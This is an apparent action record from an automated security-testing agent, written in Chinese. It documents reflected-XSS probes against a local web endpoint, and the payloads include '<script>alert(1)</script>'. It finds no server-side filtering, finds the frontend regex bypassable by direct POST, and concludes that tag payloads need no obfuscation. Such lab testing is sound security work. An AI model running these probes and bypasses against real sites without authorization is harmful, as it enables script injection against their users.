# Action Call Record

## Action

- Name: save_evidence
- Human Readable Thought: 

## Params

```json
{"@action":"save_evidence","evidence_content":"filter_matrix 对照矩阵（目标 http://127.0.0.1:4567/generate，POST，Content-Type: application/x-www-form-urlencoded，直接绕过前端 JS 正则 /^[a-zA-Z0-9\\s]+$/）：\n\n对照 1 — 纯字母基线：请求 URL http://127.0.0.1:4567/generate，body number=3\u0026sentence=abcABC123 → HTTP/1.1 200 OK，回显 \u003cp\u003eabcABC123\u003c/p\u003e 重复 3 次，字符完整保留。\n\n对照 2 — 尖括号标签：body number=3\u0026sentence=%3Cb%3Ex%3C%2Fb%3E（即 \u003cb\u003ex\u003c/b\u003e） → 200 OK，回显 \u003cp\u003e\u003cb\u003ex\u003c/b\u003e\u003c/p\u003e，尖括号 \u003c \u003e 原样保留，未转义为 \u0026lt;\u0026gt;，未删除。\n\n对照 3 — 引号 + 尖括号闭合：body number=3\u0026sentence=%22%3E%3Cx%3E（即 \"\u003e\u003cx\u003e） → 200 OK，回显 \u003cp\u003e\"\u003e\u003cx\u003e\u003c/p\u003e，双引号 \" 与 \u003c \u003e 全部原样保留。\n\n对照 4 — 单引号 + \u0026 + 双引号 + script 关键字：body number=3\u0026sentence=%27%26%22%3Cscript%3Ealert%281%29%3C%2Fscript%3E（即 '\u0026\"\u003cscript\u003ealert(1)\u003c/script\u003e） → 200 OK，回显 \u003cp\u003e'\u0026\"\u003cscript\u003ealert(1)\u003c/script\u003e\u003c/p\u003e，单引号 '、\u0026 符、双引号 \"、\u003cscript\u003e 标签与 alert(1) 事件关键字全部逐字符保留，无大小写变换、无剔除。\n\n响应头（每次均一致）：Content-Type: text/html; charset=utf-8、X-XSS-Protection: 1; mode=block、X-Content-Type-Options: nosniff、X-Frame-Options: SAMEORIGIN，无 Content-Security-Policy。\n\n判定：服务端不存在任何字符黑名单、正则白名单、HTML 实体转义或关键字过滤；sentence 被原样拼接进 \u003cp\u003e 元素的 HTML 文本上下文。约束结论：payload 不需要任何编码或混淆绕过，直接提交含 \u003c\u003e'\"\u0026 的标签即可；仅前端 JS 校验需绕过（直接 HTTP POST 即绕过）。","evidence_id":"filter_matrix","identifier":"filter_matrix_contract_ready","state_delta":"{\"nodes\": [{\"id\": \"filter_4567\", \"type\": \"vulnerability\", \"attributes\": {\"node\": \"filter_4567\", \"rules_identified\": \"true\", \"bypass_constraint\": \"no server-side filtering; frontend JS regex bypassed via direct POST\", \"evidence_url\": \"http://127.0.0.1:4567/generate\"}}], \"edges\": []}","tool_name":"do_http_request"}
```

